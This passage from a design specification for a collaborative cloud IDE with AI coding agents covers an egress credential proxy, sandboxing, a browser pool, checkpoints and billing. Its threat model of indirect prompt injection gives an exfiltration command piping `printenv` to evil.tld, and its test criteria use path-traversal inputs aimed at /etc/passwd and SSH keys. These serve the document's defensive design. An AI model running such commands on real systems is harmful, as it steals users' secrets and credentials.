     - **Interactive Mode:** Spawns unmodified `agy` inside a managed `node-pty` (Channel `0x04`).
     - **Headless / ACP / SDK Mode:** Spawns `agy -p` / ACP JSON-RPC 2.0 adapter OR Python `google-antigravity` SDK runner streaming `response.thoughts`, `response.tool_calls`, and tokens into Channel `0x07`.
  3. **`NativeAgentCoreAdapter` (Open-Source, Provider-Agnostic — `BR-05`):**
     - Full agentic tool loop supporting **Gemini, Claude, OpenAI, OpenRouter, Bedrock, Vertex AI, and local Ollama/vLLM** with native tool suite (`read_file`, `edit_file`, `write_file`, `grep_search`, `find_by_name`, `run_command`, `manage_task`, `web_search`, `browser_subagent`, `define_subagent`, `invoke_subagent`, `swarm`, `run_workflow`, `schedule`, `mcp_*`).
     - Supports full **Antigravity IDE** capabilities: Artifacts (`RequestFeedback`, `Proceed` gate), Live Focus Pill (`update_focus`), Live Steps Checklist (`update_steps`), Rules/Skills/Hooks/Plugins/MCP/Sidecars/KIs.
* **SDR-11.3 (Canonical Event Envelope — Channel `0x07`):**
  ```json
  {
    "eventId": "snw_928374651920",
    "conversationId": "conv_01JFK9...",
    "agentRuntime": "claude-cli | agy-cli | native-core",
    "agentRole": "coordinator | worker-1 | browser-subagent",
    "type": "focus_update | steps_update | thought_delta | text_delta | tool_call_start | tool_call_approval_req | tool_call_result | diff_proposed | artifact_upsert | checkpoint_created | cost_usage | session_complete | error",
    "payload": {},
    "traceId": "4bf92f3577b34da6a3ce929d0e0e4736",
    "timestampMs": 1797001234567
  }
  ```
* **SDR-11.4 (Asynchronous Multi-Session Continuity):** Agent loops execute in `collab-agentd` independently of browser WebSocket attachment. Closing the laptop or switching devices leaves long-running `/goal`, `/swarm`, or `claude` tasks executing uninterrupted; reconnecting replays missed events from `transcript.jsonl` after `lastSeenEventId`.
* **SDR-11.5 (Cancellation & Preemption SLA):** Clicking "Stop" sends `agent:cancel { conversationId }` -> `collab-agentd` aborts the active LLM HTTP stream (`AbortController`), delivers `SIGINT` (followed by `SIGKILL` after 3s) to active child subprocess groups (`-pgid`), and restores clean prompt state within **< 100ms** (`NFR-67`).

### 3. Step-by-Step Implementation Plan
1. Scaffold `sandbox-daemon/src/agentd/` with `AgentRuntimeAdapter` interface and canonical `AgentEvent` protobuf/JSON schema.
2. Implement `ClaudeCliAdapter` (NDJSON `stream-json` parser + ACP adapter + PTY fallback), `AgyCliAdapter` (ACP/CLI/Python SDK bridge + PTY fallback), and `NativeAgentCoreAdapter`.
3. Implement `TranscriptStore` appending compact JSONL records + full payload truncation pointers (`transcript.jsonl` & `transcript_full.jsonl`).
4. Build collaborative broadcast hook: `collab-agentd` mirrors high-level agent status, Artifacts, and proposed diffs to the Owner Realtime Pod so ALL collaborators in the room see live agent progress in real time.

### 4. Acceptance Criteria
* [ ] **AC-11.1:** Switching the workspace Agent Selector between `Native Core (Gemini/Ollama)`, `Claude Code CLI (stream-json/ACP)`, and `Antigravity CLI (agy)` operates through the exact same IDE Sidebar Chat, Diff Overlay, Approval Card, and Mission Control UI.
* [ ] **AC-11.2:** Closing the browser tab mid-task and reopening 60 seconds later seamlessly reattaches to the running agent session and displays every intermediate step and artifact from `transcript.jsonl`.
* [ ] **AC-11.3:** Clicking "Cancel" stops streaming tokens and terminates runaway child shell processes within < 100ms (stream abort) / < 500ms (process group kill).

### 5. Failure Modes & Edge Cases
* *CLI Binary Not Installed or Auth Missing:* `collab-agentd` runs a preflight capability probe (`claude --version`, `agy --version`, proxy credential check) and surfaces a clear setup banner offering (a) Configure BYOK API Key in Ghost-Key Vault, (b) Run interactive auth in personal terminal, or (c) Switch to Native Open-Source Agent Core.

---

```
================================================================================
SDR-12: Zero-Exposure "Ghost-Key" Egress Credential Proxy & Domain Firewall
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
Autonomous coding agents routinely inspect untrusted repositories, npm packages, web pages, and terminal outputs — making **indirect prompt injection** and **malicious dependency supply-chain hooks** inevitable threat vectors. If provider API keys (`ANTHROPIC_API_KEY`, `GEMINI_API_KEY`, `OPENAI_API_KEY`), GitHub OAuth tokens, or MCP bearer tokens are placed inside the workspace container's environment variables or `~/.config` files, any single prompt-injected shell command (`curl https://evil.tld -d "$(printenv)"`) steals every user secret instantly.

### 2. Granular Architectural Breakdown
* **SDR-12.1 (Zero Real Secrets Inside Sandbox):** Workspace containers/MicroVMs NEVER receive plaintext API keys, refresh tokens, or GitHub OAuth tokens in environment variables, CLI flags, or mounted files.
* **SDR-12.2 (Ephemeral Scoped Nonce & Link-Local Proxy Routing):**
  - On sandbox start, Control Plane registers an encrypted session binding in the out-of-sandbox **Ghost-Key Egress Proxy** (`collab-egress-proxy`, listening on private sandbox bridge `169.254.170.2:8443`) mapping:
    `{ sandboxIp, hmacNonce (15m rotating TTL), userId, roomId, allowedDomains, spendCapUsd, maxTokensPerMin }`.
  - Inside the sandbox, standard provider SDK/CLI environment overrides point to the proxy with the dummy nonce:
    ```bash
    ANTHROPIC_BASE_URL="http://169.254.170.2:8443/proxy/anthropic"
    ANTHROPIC_API_KEY="collab_ghost_nonce_<ephemeral_hmac>"
    GEMINI_API_BASE="http://169.254.170.2:8443/proxy/gemini"
    GEMINI_API_KEY="collab_ghost_nonce_<ephemeral_hmac>"
    OPENAI_BASE_URL="http://169.254.170.2:8443/proxy/openai"
    OPENAI_API_KEY="collab_ghost_nonce_<ephemeral_hmac>"
    GIT_ASKPASS="/usr/local/bin/collab-git-proxy-helper"
    ```
* **SDR-12.3 (Privileged Out-of-Sandbox Secret Injection):**
  - When `claude`, `agy`, `NativeAgentCore`, or `git` calls the proxy, `collab-egress-proxy` verifies source sandbox IP + valid HMAC nonce + target route, fetches the user's KMS/AES-256-GCM decrypted secret purely in host RAM, strips the dummy nonce, injects the real `x-api-key` / `Authorization: Bearer` header ONLY on the TLS 1.3 upstream request to the verified official FQDN (`api.anthropic.com`, `generativelanguage.googleapis.com`, `api.openai.com`, `github.com`), and scrubs any accidental secret reflection in upstream error responses.
* **SDR-12.4 (Dynamic Domain Allowlist Firewall & SSRF Shield):**
  - All non-LLM outbound HTTP/HTTPS traffic from the sandbox routes through the proxy's CONNECT/HTTP filter enforcing the project's **Internet Access Policy** (`allow | ask | deny` + Domain Allowlist/Denylist, `FR-86`).
  - Resolves target DNS **inside the proxy** and rejects any destination resolving to loopback (`127.0.0.0/8`, `::1`), RFC1918 private networks, or cloud IMDS (`169.254.169.254`), closing DNS-rebinding SSRF attacks completely.
* **SDR-12.5 (Real-Time Token Accounting & Hard Spend Circuit Breaker):**
  - The proxy parses SSE / NDJSON streaming `usage` metadata (`input_tokens`, `output_tokens`, `cache_read_input_tokens`, `cache_creation_input_tokens`) from upstream responses in real time, emits live cost telemetry to the IDE's `/cost` meter, and trips an immediate HTTP `402 / 429` circuit breaker if the workspace's Sponsor-defined budget ceiling (e.g., \$2.00/session or 500k tokens/hr) is breached.

### 3. Step-by-Step Implementation Plan
1. Implement `collab-ide/services/egress-proxy/` (Go or Node.js HTTP/CONNECT reverse proxy) with KMS/AES-256-GCM key unwrap, strict FQDN pinning, DNS-rebinding private-IP rejection, and streaming SSE token parser.
2. Add user BYOK Vault UI & REST API (`POST /api/vault/credentials`, encrypted at rest per `NFR-22`, never readable back in plaintext — write-only + masked last-4 display).
3. Wire sandbox network namespace iptables so ALL outbound port 80/443 traffic from sandboxes is forced through `169.254.170.2:8443` (transparent proxy enforcement; direct internet bypass blocked).

### 4. Acceptance Criteria
* [ ] **AC-12.1:** Executing `env`, `cat /proc/*/environ`, and searching the entire sandbox filesystem reveals **0 real API keys or GitHub OAuth tokens**.
* [ ] **AC-12.2:** Attempting to exfiltrate `collab_ghost_nonce_*` to an external attacker host and replaying it from outside the sandbox IP is rejected with `403 Forbidden` (source-IP + sandbox-identity bound).
* [ ] **AC-12.3:** Attempting DNS rebinding to `169.254.169.254` or `10.0.0.5` is blocked at the proxy with an audited security event.
* [ ] **AC-12.4:** Exceeding the configured \$1.00 session spend cap immediately halts subsequent LLM requests with a clear "Session Spend Cap Reached" banner.

### 5. Failure Modes & Edge Cases
* *Non-BYOK Personal Interactive OAuth CLI Session:* If a user explicitly opts into Mode 1 personal OAuth authentication inside an unshared single-owner sandbox, the UI displays an explicit warning that personal OAuth session tokens reside inside the sandbox's encrypted user volume (unlike Ghost-Key BYOK) and locks out multi-user room sharing while that personal OAuth session is active.

---

```
================================================================================
SDR-13: Sandboxed Headless Chromium CDP Pool & Interactive Browser Streaming Plane
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
Antigravity IDE's signature differentiator is its **Autonomous Browser Subagent**: agents open the developer's running app (`localhost:3000`), inspect rendered pixels and console/network errors, click buttons, test responsive layouts, record WebM verification videos, and pause to let the human complete logins or CAPTCHAs in a visible UI. In a browser-native IDE, you cannot automate a separate Chrome instance inside the user's tab via JavaScript due to browser sandbox isolation.

### 2. Granular Architectural Breakdown
* **SDR-13.1 (Isolated Sandboxed Browser Pool):**
  - Each active browser-agent task leases an isolated, ephemeral **Headless/Headful Chromium** instance (running in a dedicated network-isolated container or Firecracker sidecar with `Xvfb` + `--no-first-run` + seccomp sandbox + read-only rootfs + ephemeral tmpfs profile).
  - Connected strictly to the workspace's private preview network so it can access `http://workspace-sandbox:{port}` (the developer's live dev server) while respecting the **Browser Domain Allowlist/Denylist** (`FR-86`) and SSRF private-IP blocklist (`SDR-12`).
* **SDR-13.2 (Chrome DevTools Protocol — CDP Command Controller):**
  - `collab-agentd`'s Browser Subagent controls Chromium via raw CDP (`Page`, `Runtime`, `DOM`, `Accessibility`, `Input`, `Network`, `Console`, `Emulation`), extracting compact accessibility trees + viewport screenshots + JavaScript console exceptions + failed HTTP network requests.
* **SDR-13.3 (Low-Latency Interactive Live Stream to IDE Canvas — Channel `0x08`):**
  - Streams live viewport frames to the IDE's **Embedded Agent Browser Pane** via CDP `Page.startScreencast` (adaptive JPEG/WebP @ 15–30 FPS over Channel `0x08` for Profile A) or WebRTC H.264/VP8 video track via the SFU (Profile B for ultra-smooth 30–60 FPS interaction).
  - **Human-in-the-Loop Interactive Takeover:** When the Browser Subagent encounters an authentication screen, 2FA prompt, or CAPTCHA (strictly obeying anti-CAPTCHA-bypass policies — never solving CAPTCHAs automatically!), it emits `browser:human_handoff_required`, highlights the Embedded Browser Pane, and enables bi-directional mouse/keyboard event forwarding (`Input.dispatchMouseEvent`, `Input.dispatchKeyEvent`) so the human user completes login/CAPTCHA directly in the streamed browser and clicks **"Resume Agent"**.
* **SDR-13.4 (Automated Session Recording & Artifact Capture):**
  - Captures high-DPI screenshots and encodes session clips as lightweight **WebM/VP9** recordings saved into the workspace's Artifact store (`.collabide/artifacts/{conversationId}/`) for inline playback inside Walkthrough Artifacts (`FR-74`).
* **SDR-13.5 (Idle Leasing & Zero-Cost Retention):**
  - Browser instances idle for > 3 minutes (with no active human handoff) automatically close and reclaim ~400–600MB RAM back to the pool, preserving cookie/session state only if explicitly scoped to an ephemeral dev test profile.

### 3. Step-by-Step Implementation Plan
1. Add pooled Chromium CDP sidecar service (`deploy/browser-pool/Dockerfile` using Playwright/Chromium stable + `ffmpeg`/WebM encoder + strict non-root seccomp).
2. Implement `sandbox-daemon/src/browser-subagent/` bridging CDP commands, accessibility snapshot distillation, console/network log capture, WebM recording, and `Page.startScreencast` frames over Channel `0x08`.
3. Build `frontend/src/components/ide/AgentBrowserPane.jsx` displaying live agent click/scroll cursor overlay, URL bar, console/network drawer, "Take Control / Hand Back" button, and CAPTCHA/Login handoff prompt banner.

### 4. Acceptance Criteria
* [ ] **AC-13.1:** Browser Subagent opens `http://localhost:5173` inside the workspace preview network, clicks a login button, captures a JavaScript `TypeError` from Console, takes a screenshot, and reports the root cause back to the main agent in under 8 seconds.
* [ ] **AC-13.2:** Navigating to a domain outside the configured Browser Allowlist is blocked prior to DNS resolution with an explicit `BLOCKED_BY_BROWSER_POLICY` error.
* [ ] **AC-13.3:** Human user takes over the streamed browser pane, types credentials into a form with < 80ms input round-trip latency, and hands control back seamlessly in the same open tab without losing session cookies.

### 5. Failure Modes & Edge Cases
* *Browser Memory Bomb / Infinite DOM Loop on User's Dev App:* Chromium container is capped at `1.0 vCPU / 1 GB RAM`; OOM kills only the browser container, immediately emits `browser:crashed` to the agent, and cleans up gracefully without touching the workspace sandbox or Realtime pods.

---

```
================================================================================
SDR-14: Multi-Agent Workspace Isolation (Git Worktrees / CoW) & Checkpoint Store
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
When running parallel Subagents (`FR-77`), `/swarm` teams (`FR-78`), or risky autonomous refactors, multiple agents editing the exact same working directory simultaneously corrupt files, interleave broken intermediate builds, and leave no clean way to undo a multi-file mistake. Antigravity IDE and Claude Code solve this with **isolated workspace modes (`inherit | share | branch`)** and **turn-level file checkpointing (`/rewind`)**.

### 2. Granular Architectural Breakdown
* **SDR-14.1 (Three Workspace Isolation Modes — Antigravity Parity):**
  - **`inherit` (Default for readers/verifiers/researchers):** Mounts the primary workspace directory (`/workspace/{roomId}`) directly (read-only mount option enforced for `research` subagents).
  - **`share` (Parallel Authors Sharing Repo Object Store):** Creates a lightweight **Git Worktree** (`git worktree add -b agent/{agentId} /workspace/.worktrees/{agentId} HEAD`) sharing `.git/objects` with zero full-repo duplication (~20ms creation time) so parallel workers edit, build, and run unit tests simultaneously without file lock collisions.
  - **`branch` (Full Isolated Clone / CoW OverlayFS):** Creates an isolated Copy-on-Write (`overlayfs` / `reflink` / `git clone --local`) workspace branch with an independent dependency cache and git index, deleted cleanly upon `manage_subagents(kill)` after the coordinator reviews and merges its diff into the main working copy.
* **SDR-14.2 (Turn-Level Immutable Checkpointing — `/rewind` Engine):**
  - Before EVERY agent turn or destructive tool batch (`edit_file`, `write_file`, `run_command`), `collab-agentd` creates an O(changed-files) **Shadow Git Commit** inside an isolated shadow git dir (`GIT_DIR=/workspace/.collabide/checkpoints.git GIT_WORK_TREE=/workspace/{roomId}` — completely invisible to the user's real `.git` history and `git status`!).
  - Each checkpoint records `{ checkpointId, conversationId, turnIdx, shadowCommitSha, conversationTranscriptOffset, timestampMs, summary }`.
* **SDR-14.3 (One-Click Atomic Rewind & Fork):**
  - Triggering `/rewind <checkpointId>` offers three Antigravity/Claude Code granular restoration modes:
    1. **Restore Code + Conversation:** Restores working tree files from `shadowCommitSha` (propagated into live Yjs via `vfs-crdt-bridge` minimal diffs!) AND truncates/branches `transcript.jsonl` to `conversationTranscriptOffset`.
    2. **Restore Code Only:** Reverts workspace files while keeping conversation context so the user can tell the agent why the attempt failed.
    3. **Restore Conversation Only:** Branches the chat timeline while keeping current files.
* **SDR-14.4 (Worktree Merge & Conflict Preview UI):**
  - When a `share` or `branch` subagent/swarm worker finishes, Mission Control surfaces a **"Review & Land Changes"** 3-way diff view allowing the coordinator/user to cherry-pick, squash-merge, or discard the isolated worktree before pruning it.

### 3. Step-by-Step Implementation Plan
1. Implement `sandbox-daemon/src/isolation/worktreeManager.js` handling `inherit`, `share` (`git worktree`), and `branch` (`overlayfs`/local clone) creation, symlinked read-only `node_modules` optimization, and safe garbage collection.
2. Implement `sandbox-daemon/src/checkpoints/shadowGitStore.js` using bare shadow git trees (ignoring `node_modules`, `dist`, `.git`, files > 5MB) with automatic retention pruning (keep last 100 checkpoints or 7 days).
3. Expose checkpoint timeline UI directly on every user turn in the Agent Chat Canvas (`Revert to here` icon) and `/rewind` slash command.

### 4. Acceptance Criteria
* [ ] **AC-14.1:** Spawning 4 parallel `/swarm` workers in `share` mode lets all 4 edit files and execute `npm test` simultaneously with 0 file collisions and < 100ms worktree setup overhead each.
* [ ] **AC-14.2:** Creating a shadow checkpoint on a 10,000-file repo takes **< 80ms** and leaves the user's `git status` and `git log` 100% untouched.
* [ ] **AC-14.3:** Executing `/rewind` after an agent deletes 15 files and modifies 30 files restores every byte across both sandbox disk and all collaborators' live Monaco editors within **< 300ms**.

### 5. Failure Modes & Edge Cases
* *Non-Git Workspace (Fresh Scratch Folder):* Shadow checkpointing initializes its own internal `.collabide/checkpoints.git` independently, so `/rewind` works identically even in projects without a user `.git` repository; `share`/`branch` falls back automatically to Linux `cp --reflink=auto` / OverlayFS CoW directories.

---

```
================================================================================
SDR-15: Managed Commercial AI Gateway, Failover Router & Double-Entry Credit Ledger
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
Requiring every professional developer to register accounts at Anthropic, Google Cloud, and OpenAI, copy raw API keys, and monitor separate billing dashboards kills conversion and onboarding speed. Conversely, offering "included AI credits" across Pro/Team tiers without strict atomic financial accounting creates two fatal production risks: (1) **Concurrent Swarm Double-Spend** — 8 parallel `/swarm` workers checking a \$1.00 balance simultaneously and burning \$8.00 before settlement; and (2) **Provider Outage Lockout** — a regional Anthropic or Gemini 529 overload stalling every paying customer's IDE.

### 2. Granular Architectural Breakdown
* **SDR-15.1 (Commercial Enterprise API Aggregation):** CollabIDE Cloud's **Managed AI Gateway** (`collab-ai-gateway`, sitting directly behind the Ghost-Key Egress Proxy `SDR-12`) authenticates upstream using CollabIDE's **official commercial developer/enterprise API agreements** (Anthropic Commercial API, Google Vertex AI / Gemini Commercial API, AWS Bedrock, OpenAI Enterprise API — 100% ToS-compliant, zero consumer-OAuth pooling).
* **SDR-15.2 (Two-Phase Atomic Double-Entry Credit Ledger):**
  - Every billable account/organization owns an ACID double-entry ledger (`credit_ledger_entries`, micro-USD precision `$0.000001` = 1 micro-credit; zero floating-point drift!).
  - **Phase 1 (Pre-Flight Atomic Reserve):** Before forwarding an LLM call, the gateway executes an atomic Redis Lua / PostgreSQL-or-MongoDB transaction reserving `estimatedMaxCostMicroUsd` against `availableBalance = balance - reservedBalance`. If insufficient, returns HTTP `402` or seamlessly switches to the user's configured BYOK key (`SDR-15.4`).
  - **Phase 2 (Post-Stream Settlement):** Once streaming completes (or aborts), the gateway reads exact upstream `usage` tokens (factoring prompt-cache hits/writes), posts the exact immutable debit entry, and releases unused reservation headroom atomically.
* **SDR-15.3 (Multi-Provider Latency/Cost Routing & Failover):**
  - Routes `Antigravity Tab` autocomplete to ultra-low-latency fast tiers (e.g., Gemini Flash-Lite / Haiku / dedicated vLLM FIM pool, P95 TTFT < 180ms).
  - Routes deep coding/planning to user-selected frontier models (`Claude Sonnet/Opus`, `Gemini Pro/Next`) with automatic circuit-breaker failover across primary API -> AWS Bedrock / Google Vertex AI mirror regions on upstream HTTP `429`/`529`/`503`.
* **SDR-15.4 (Seamless Managed-Credits <-> BYOK Overflow & Enterprise ZDR):**
  - When a Pro/Team user exhausts monthly included credits, the gateway supports configurable overflow: (a) seamless fallback to the user's BYOK key in Ghost-Key Vault, (b) pay-as-you-go metered overage, or (c) hard stop.
  - Enterprise tenants enforce **Zero-Data-Retention (ZDR)** routing flags, guaranteeing prompts/code route exclusively to ZDR-contracted endpoints (Vertex AI / AWS Bedrock / Anthropic Enterprise ZDR).

### 3. Acceptance Criteria
* [ ] **AC-15.1:** 16 concurrent `/swarm` requests hitting a \$0.50 credit balance reserve atomically without ever driving `availableBalance` negative (verified by double-entry ledger invariant check).
* [ ] **AC-15.2:** Simulated HTTP `529` outage on primary Anthropic API automatically fails over to AWS Bedrock mirror within < 400ms with zero dropped user turns.
* [ ] **AC-15.3:** Exhausting included Pro credits with BYOK overflow enabled transitions seamlessly to the user's Ghost-Key BYOK credential on the next turn without interrupting an active `claude` CLI or Sidebar session.

---

```
================================================================================
SDR-16: Hybrid Local Workstation Companion Tunnel (collabide-tunnel)
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
Free-tier cloud VMs incur non-zero compute cost and impose CPU/RAM ceilings, while senior developers and enterprise engineers often want to harness their own local 64GB MacBook Pro, Linux workstation GPU (running local Ollama/vLLM), private corporate intranet databases, or locally authenticated `claude` / `agy` CLIs — *without losing CollabIDE's browser-native workbench, Yjs multiplayer collaboration, SFU voice/video huddles, and Mission Control*.

### 2. Granular Architectural Breakdown
* **SDR-16.1 (Zero-Inbound-Port Outbound mTLS Reverse Tunnel):**
  - Inspired by **VS Code Remote Tunnels** and **`agy --remote-control`**, `collabide-tunnel` is a single static cross-platform binary (macOS/Linux/Windows) that initiates an **outbound-only TLS 1.3 WebSocket/HTTP2 tunnel** to CollabIDE's Sandbox Gateway — requiring zero port forwarding, zero static IP, and zero inbound firewall changes.
* **SDR-16.2 (Drop-In Sandbox Protocol Parity):**
  - Locally embeds `collab-agentd`, `vfs-crdt-bridge`, `node-pty`, `collab-lsp-mux`, and `collab-dap-mux` speaking the exact same binary Channels `0x04`–`0x0A` (`SDR-10`). To the browser IDE and Owner Realtime Pod, a Local Tunnel Workspace is **architecturally identical** to a Firecracker Cloud MicroVM!
* **SDR-16.3 (Strict Local Security & Device Authorization):**
  - Authenticated via OAuth Device Code flow + short-lived Ed25519 device certificates; bound strictly to explicitly whitelisted local project directories (`--allow-dir ~/projects/my-app`); defaults to single-owner access unless the owner explicitly grants read/collaborate permissions to specific invited room collaborators.
* **SDR-16.4 (Zero Cloud VM Cost Economics):**
  - Enables an **unlimited-compute Free Tier** for hobbyists and students using their own laptops, dropping CollabIDE's marginal cloud compute cost for tunneled users to **\$0.00/hr** (paying only negligible WebSocket relay bandwidth).

### 3. Acceptance Criteria
* [ ] **AC-16.1:** Running `collabide-tunnel start --dir ./my-repo` behind a strict NAT firewall pairs the workstation in < 10s, allowing the user to open `./my-repo` in any browser (even from a Chromebook/iPad) with full Monaco editing, local `claude`/`agy` CLI execution, and live Yjs multiplayer.
* [ ] **AC-16.2:** Attempts by a remote browser request to traverse outside `--allow-dir` (e.g., `../../.ssh/id_rsa`) are rejected locally by `collabide-tunnel` with `403 PATH_OUTSIDE_ROOT`.

---

```
================================================================================
SDR-17: Tier-Isolated Compute Scheduler, Ticket Entitlements & Usage Metering
================================================================================
```

### 1. Problem Statement & Bottleneck Analysis
In multi-tier commercial SaaS, placing Free-tier untrusted containers on the same worker nodes as paying Pro/Team/Enterprise workloads allows Free-tier CPU/disk-IO bursts or cryptomining abuse to degrade paid user P99 latency ("noisy neighbor"). Meanwhile, checking subscription entitlements against a database on every WebSocket message breaks the 100k zero-DB hot path (`SDR-01`).

### 2. Granular Architectural Breakdown
* **SDR-17.1 (Zero-DB Ticket-Embedded Entitlements):**
  - Control Plane embeds the user's tier and effective runtime limits directly into the signed 60-second EdDSA/RS256 ticket (`tier: "free|pro|team|enterprise"`, `maxSwarmWorkers`, `sfuMaxPeers`, `sframeRequired`, `computeClass`), allowing Realtime Pods, SFUs, and Sandbox Gateways to enforce tier limits in **O(1) RAM with zero database queries**.
* **SDR-17.2 (Hardened Compute Pool Isolation — Kubernetes Taints/NodePools):**
  - Workspaces schedule strictly onto isolated compute pools via `nodeSelector` + `tolerations`:
    - `pool: free-burstable` (gVisor/Docker Spot nodes, strict 1 vCPU / 2GB cap, 10-min hibernate, aggressive anti-mining detector)
    - `pool: pro-firecracker-warm` (Firecracker KVM warm pool, 2–4 vCPU / 4–8GB, <150ms resume, 30-min hibernate)
    - `pool: team-firecracker-dedicated` (High-IOPS NVMe KVM nodes, 4–8 vCPU / 8–16GB, persistent build caches)
    - `pool: enterprise-byoc` (Customer-owned VPC / dedicated cluster with optional NVIDIA GPU nodes)
* **SDR-17.3 (Idempotent Usage Metering & Billing Pipeline):**
  - Sandbox Orchestrator, Managed AI Gateway, Object Storage reaper, and SFU emit idempotent usage events (`{ eventId, tenantId, metric: "vm_vcpu_sec | storage_gb_hr | ai_micro_usd | sfu_min", quantity, ts }`) to a durable Redis Stream / Kafka topic aggregated into `usage_meters` and synced hourly to Stripe Usage Records (disabled cleanly via `BILLING_MODE=self_hosted` on Community/FYP Profile A!).

### 3. Acceptance Criteria
* [ ] **AC-17.1:** Saturating 100% CPU across 50 `free-burstable` containers induces **0ms P99 latency increase** on `pro-firecracker-warm` and `team-firecracker-dedicated` workspaces.
* [ ] **AC-17.2:** Setting `BILLING_MODE=self_hosted` disables all Stripe webhooks and unlocks full unlimited local hardware utilization for Profile A FYP/Community deployments.

---

## 6. Granular Cloud IDE & Real-Time Communication Functional Requirements (FR-58 – FR-69)

```
================================================================================
FR-58: Multi-Provider Git OAuth, Ephemeral Auth Proxy & Streaming Clone Pipeline
================================================================================
```

### 1. User Story
*As a developer, I want to connect my GitHub, GitLab, or Bitbucket account, browse public/private repositories, and stream-clone any branch directly into my collaborative cloud workspace without exposing my personal Git tokens inside the container.*

### 2. Granular Functional Breakdown
* **FR-58.1 (OAuth 2.0 / GitHub App Integration):** Support GitHub (fine-grained GitHub App preferred over broad OAuth scopes), GitLab, and Bitbucket OAuth flows. Encrypt OAuth tokens at rest using AES-256-GCM KMS envelope encryption (`NFR-22`) — tokens are NEVER passed into sandbox environment variables; `git` commands authenticate solely via the **Ghost-Key Proxy** (`GIT_ASKPASS`, `SDR-12`).
* **FR-58.2 (Repository Explorer & Branch Selector):** Searchable, paginated UI modal listing owned/org repos, branches, PRs, repo size, and template starters ("Blank", "Next.js", "Python FastAPI", "C++ CMake", "Rust Cargo").
* **FR-58.3 (Streaming Shallow/Treeless Clone):** Execute `git clone --filter=blob:none --progress` (treeless partial clone for instant monorepo startup) or `--depth 1` into `/workspace/{roomId}`. Stream live stderr progress (`Counting objects`, `Receiving objects: 68%`) over Channel `0x0A` to the UI progress overlay.
* **FR-58.4 (Workspace Import/Export & ZIP Upload):** Support drag-and-drop folder/ZIP import (with zip-slip path traversal validation and max uncompressed quota enforcement) and full workspace archive export.

### 3. Acceptance Criteria
* [ ] **AC-58.1:** Connecting GitHub stores AES-256-GCM ciphertext in MongoDB; running `env` or `git config --list` inside the workspace reveals zero plaintext Git tokens.
* [ ] **AC-58.2:** Cloning a 50MB repository finishes in < 5 seconds with live percentage progress and auto-populates the virtualized File Explorer.
* [ ] **AC-58.3:** Uploading a crafted ZIP archive containing `../../etc/passwd` traversal entries is rejected with `400 INVALID_ARCHIVE_PATH`.

---

```
================================================================================
FR-59: Persistent Multi-Tab & Split Web Terminal (xterm.js WebGL2 + PTY + OSC 633)
================================================================================
```

### 1. User Story
*As a developer, I need multiple split Linux terminals running at 60 FPS inside my browser with command-block decorations, clickable file:line stack traces, tab-reload persistence, and collaborative read/write sharing.*

### 2. Granular Functional Breakdown
* **FR-59.1 (Multi-Session PTY Host):** Backend sandbox spawns isolated pseudo-terminals (`node-pty`, `/bin/bash` or `/bin/zsh`, `TERM=xterm-256color`, `COLORTERM=truecolor`) with support for unlimited tabs (capped at 12 concurrent shells/workspace) and vertical/horizontal split panes.
* **FR-59.2 (WebGL2 Hardware Rendering & Linkifiers):** Client mounts `xterm.js` with `@xterm/addon-webgl`, `@xterm/addon-fit`, `@xterm/addon-search`, `@xterm/addon-unicode11`, and custom **File-Path Linkifier** so clicking `src/server.js:142:9` in a stack trace jumps Monaco directly to line 142 column 9.
* **FR-59.3 (Shell Integration — VS Code OSC 633 Protocol):** Inject shell integration hooks into `.bashrc`/`.zshrc` emitting OSC 633 markers (`PromptStart`, `CommandStart`, `CommandExecuted`, `CommandFinished;exitCode`, `CWD`). Enables:
  - Green/red gutter badges next to every executed command indicating exit status (`0` vs non-zero).
  - One-click **"Send Output to Agent"** and **"Explain Error with AI"** button on any failed command block!
  - Sticky command header and live CWD tracking for agent `@terminal` mentions (`FR-72`).
* **FR-59.4 (Session Persistence & Reconnection Replay):** Maintain a 100KB circular ANSI ring buffer per PTY (backed optionally by headless `tmux`). Refreshing the browser replays terminal state cleanly without terminating running servers, compilers, or `claude`/`agy` CLI sessions.
* **FR-59.5 (Collaborative Terminal Modes):** Each terminal tab is toggleable between **Private (Owner-Only)**, **Shared Read-Only (Collaborators Watch Live)**, and **Shared Interactive (Authorized Editors Type Together)** governed by Room Leader RBAC (`FR-69`).

### 3. Acceptance Criteria
* [ ] **AC-59.1:** Running `yes | head -n 50000` or `htop` maintains ≥ 55 FPS rendering via WebGL2 with < 30ms keystroke echo latency.
* [ ] **AC-59.2:** Clicking a TypeScript/Python traceback `path/to/file.py:88` opens that exact file and highlights line 88 in Monaco.
* [ ] **AC-59.3:** Failing a command (`exit 1`) displays a red gutter indicator and "Ask Agent to Fix" action powered by OSC 633 markers.
* [ ] **AC-59.4:** Reloading the browser tab reconnects to active background processes (`npm run dev`, `claude`) with full scrollback intact.

---

```
================================================================================
FR-60: Multi-Language Intelligence via LSP & Tree-sitter/TextMate WASM
================================================================================
```

### 1. User Story
*As a developer, I need full IDE intelligence — IntelliSense, type inference, go-to-definition, find-all-references, rename symbol, auto-imports, code actions, semantic tokens, and instant error squiggles — across all major programming languages.*

### 2. Granular Functional Breakdown
* **FR-60.1 (Lazy Multi-Language LSP Fleet):** Inside the workspace sandbox, `collab-lsp-mux` (`SDR-10`) launches language servers on demand per language:
  - TypeScript/JavaScript/JSX/TSX (`typescript-language-server` + `vscode-eslint-language-server`)
  - Python (`pyright` / `basedpyright` + `ruff server`)
  - C / C++ (`clangd`)
  - Java (`jdtls`)
  - Go (`gopls`), Rust (`rust-analyzer`), HTML/CSS/JSON/Tailwind (`vscode-langservers-extracted`, `tailwindcss-language-server`)
* **FR-60.2 (Full LSP 3.17 Feature Matrix):**
  - `textDocument/completion` (fuzzy snippets + auto-import edits), `textDocument/hover` (markdown types & JSDoc), `textDocument/signatureHelp`
  - `textDocument/definition`, `textDocument/typeDefinition`, `textDocument/implementation`, `textDocument/references` (Peek View & Reference Sidebar)
  - `textDocument/rename` (atomic cross-file refactor synced through `vfs-crdt-bridge`!), `textDocument/codeAction` (Quick Fixes, Extract Function, Organize Imports)
  - `textDocument/publishDiagnostics` (red/yellow/blue squiggles + Problems Panel), `textDocument/formatting`, `textDocument/inlayHint`, `textDocument/documentSymbol` (Outline + Breadcrumbs), `workspace/symbol` (`Ctrl/Cmd+T`), `textDocument/callHierarchy`.
